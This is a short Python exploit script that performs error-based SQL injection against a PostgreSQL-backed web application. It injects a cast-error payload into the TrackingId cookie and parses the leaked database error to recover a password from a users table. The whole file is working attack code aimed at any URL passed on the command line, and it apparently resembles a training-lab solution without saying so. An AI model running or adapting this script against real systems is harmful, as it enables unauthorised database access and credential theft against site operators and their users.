#!/usr/bin/env python3
import argparse
import re
import sys
from typing import Callable

from lib.client import Target
from lib.dialects import POSTGRES

DIALECT = POSTGRES
EXPR = "SELECT password FROM users LIMIT 1"

Leak = Callable[[str], str | None]


def build_leak(target: Target) -> Leak:
    leak_re = re.compile(DIALECT.leak_re)

    def leak(expr: str) -> str | None:
        payload = f"' AND 1={DIALECT.error_cast.format(expr=expr)}{DIALECT.comment}"
        resp = target.get("/", inject={"TrackingId": payload})
        m = leak_re.search(resp.text)
        return m.group(1) if m else None
    return leak


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--session")
    args = ap.parse_args()

    if DIALECT.error_cast is None:
        sys.exit(f"{DIALECT.name} does not leak values via cast errors; use a blind oracle instead")

    with Target.from_url(args.url, session=args.session) as target:
        leak = build_leak(target)
        value = leak(EXPR)
        if value is None:
            sys.exit("no error message leaked; check injection point")
        print("recovered:", value)


if __name__ == "__main__":
    main()
